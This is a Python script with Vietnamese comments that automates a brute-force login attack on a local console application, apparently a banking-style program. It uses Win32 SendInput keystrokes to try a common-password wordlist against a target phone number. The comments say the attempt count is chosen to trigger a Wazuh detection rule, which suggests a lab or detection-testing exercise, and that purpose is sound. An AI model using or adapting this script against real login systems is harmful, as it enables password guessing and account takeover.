import ctypes
from ctypes import wintypes
import subprocess
import time
import os
import sys

# ==============================================================================
# CẤU HÌNH THÔNG SỐ TẤN CÔNG (Sửa lại cho khớp với máy của bạn)
# ==============================================================================
EXE_PATH = r".\application.exe"   # Đường dẫn tới file application.exe
TARGET_PHONE = "0999999999"       # Số điện thoại mục tiêu cần brute-force
ATTEMPTS = 15                     # Số lần thử sai (Rule Wazuh cần >= 6 trong 120s)

# Thời gian chờ (giây) - Có thể giảm xuống nếu máy chạy nhanh
STARTUP_DELAY = 1.0               # Chờ cửa sổ console khởi động xong
DB_AUTH_DELAY = 0.6               # Chờ ODBC kết nối SQL Server & hash mật khẩu
KEY_DELAY = 0.02                  # Độ trễ giữa mỗi phím gõ

# Danh sách mật khẩu thử nghiệm (sẽ lặp lại nếu ATTEMPTS > độ dài list)
WORDLIST = [
    "123456", "password", "123456789", "admin123", "qwerty",
    "111111", "000000", "abc12345", "bank2026", "iloveyou",
    "letmein", "welcome", "monkey", "dragon", "master"
]

# ==============================================================================
# CẤU TRÚC WIN32 API SENDINPUT (Giả lập bàn phím vật lý cấp OS)
# ==============================================================================
user32 = ctypes.WinDLL('user32', use_last_error=True)
INPUT_KEYBOARD = 1
KEYEVENTF_UNICODE = 0x0004
KEYEVENTF_KEYUP = 0x0002
VK_RETURN = 0x0D

class KEYBDINPUT(ctypes.Structure):
    _fields_ = [
        ("wVk", wintypes.WORD),
        ("wScan", wintypes.WORD),
        ("dwFlags", wintypes.DWORD),
        ("time", wintypes.DWORD),
        ("dwExtraInfo", ctypes.c_ulonglong)
    ]

class MOUSEINPUT(ctypes.Structure):
    _fields_ = [
        ("dx", wintypes.LONG),
        ("dy", wintypes.LONG),
        ("mouseData", wintypes.DWORD),
        ("dwFlags", wintypes.DWORD),
        ("time", wintypes.DWORD),
        ("dwExtraInfo", ctypes.c_ulonglong)
    ]

class HARDWAREINPUT(ctypes.Structure):
    _fields_ = [
        ("uMsg", wintypes.DWORD),
        ("wParamL", wintypes.WORD),
        ("wParamH", wintypes.WORD)
    ]

class INPUT_UNION(ctypes.Union):
    _fields_ = [
        ("ki", KEYBDINPUT),
        ("mi", MOUSEINPUT),
        ("hi", HARDWAREINPUT)
    ]

class INPUT(ctypes.Structure):
    _fields_ = [
        ("type", wintypes.DWORD),
        ("union", INPUT_UNION)
    ]

def send_enter():
    """Gửi phím Enter thật (VK_RETURN)"""
    inp_down = INPUT(type=INPUT_KEYBOARD, union=INPUT_UNION(ki=KEYBDINPUT(wVk=VK_RETURN)))
    inp_up = INPUT(type=INPUT_KEYBOARD, union=INPUT_UNION(ki=KEYBDINPUT(wVk=VK_RETURN, dwFlags=KEYEVENTF_KEYUP)))
    arr = (INPUT * 2)(inp_down, inp_up)
    user32.SendInput(2, ctypes.byref(arr), ctypes.sizeof(INPUT))
    time.sleep(KEY_DELAY)

def send_text(text: str):
    """Gửi từng ký tự văn bản qua Unicode event"""
    for ch in text:
        code = ord(ch)
        inp_down = INPUT(type=INPUT_KEYBOARD, union=INPUT_UNION(ki=KEYBDINPUT(wScan=code, dwFlags=KEYEVENTF_UNICODE)))
        inp_up = INPUT(type=INPUT_KEYBOARD, union=INPUT_UNION(ki=KEYBDINPUT(wScan=code, dwFlags=KEYEVENTF_UNICODE | KEYEVENTF_KEYUP)))
        arr = (INPUT * 2)(inp_down, inp_up)
        user32.SendInput(2, ctypes.byref(arr), ctypes.sizeof(INPUT))
        time.sleep(KEY_DELAY)

def send_line(text: str):
    """Gõ một chuỗi và nhấn Enter"""
    send_text(text)
    send_enter()

# ==============================================================================
# LUỒNG THỰC THI BRUTE-FORCE KHỚP VỚI CLI STATE MACHINE
# ==============================================================================
def run_bruteforce():
    if not os.path.exists(EXE_PATH):
        print(f"[!] Không tìm thấy file tại: {os.path.abspath(EXE_PATH)}")
        print("    Hãy sửa lại biến EXE_PATH ở đầu script cho đúng vị trí.")
        sys.exit(1)

    print(f"[*] Khởi chạy {EXE_PATH} trong cửa sổ Console độc lập...")
    print("[!] LƯU Ý: Không click chuột hay gõ phím trong lúc script đang chạy!")
    time.sleep(1.5)

    # Mở app trong cửa sổ console thật (không redirect stdin/stdout)
    # Thiết lập cwd là thư mục chứa exe để app tìm đúng file config/log/dll
    exe_dir = os.path.dirname(os.path.abspath(EXE_PATH))
    proc = subprocess.Popen(
        [os.path.abspath(EXE_PATH)],
        cwd=exe_dir,
        creationflags=subprocess.CREATE_NEW_CONSOLE
    )

    try:
        # 1. Chờ giao diện chính hiện lên và tự động nhận focus
        time.sleep(STARTUP_DELAY)

        # 2. Chọn menu "2" -> State::LOGIN
        print("[*] Vào màn hình Đăng nhập (chọn 2)...")
        send_line("2")
        time.sleep(0.2)

        # 3. Vòng lặp brute-force
        for i in range(ATTEMPTS):
            # Kiểm tra xem app có bị crash giữa chừng không
            if proc.poll() is not None:
                print(f"\n[!] CẢNH BÁO: Ứng dụng đã thoát bất ngờ ở lần thử #{i+1}! Exit code: {proc.returncode}")
                return

            pwd = WORDLIST[i % len(WORDLIST)]
            print(f"[+] Lần thử {i+1}/{ATTEMPTS} | SĐT: {TARGET_PHONE} | Pass: {pwd}")

            # Nhập Phone Number (getline)
            send_line(TARGET_PHONE)
            time.sleep(0.1)

            # Nhập Password (getline)
            send_line(pwd)

            # Chờ AuthService::login() truy vấn ODBC + hash + ghi log
            time.sleep(DB_AUTH_DELAY)

            # Xử lý màn hình LOGIN FAILED:
            # cin.ignore() ăn 1 ký tự + cin.get() ăn 1 ký tự -> cần gửi 2 phím Enter
            send_enter()
            send_enter()
            time.sleep(0.15)

            # Xử lý prompt "Enter 1 to Retry or 0 to Exit this action: "
            if i < ATTEMPTS - 1:
                send_line("1")  # Retry -> quay thẳng lại State::LOGIN
                time.sleep(0.15)
            else:
                send_line("0")  # Exit action -> quay về MAIN_MENU
                time.sleep(0.2)
                send_line("3")  # Thoát hẳn ứng dụng

        # Chờ tiến trình kết thúc sạch sẽ
        exit_code = proc.wait(timeout=3)
        print(f"\n[✓] HOÀN THÀNH! Đã gửi {ATTEMPTS} lần thử sai. Exit code: {exit_code}")

    except Exception as e:
        print(f"\n[!] Lỗi trong quá trình chạy: {e}")
        if proc.poll() is None:
            proc.terminate()

if __name__ == "__main__":
    run_bruteforce()
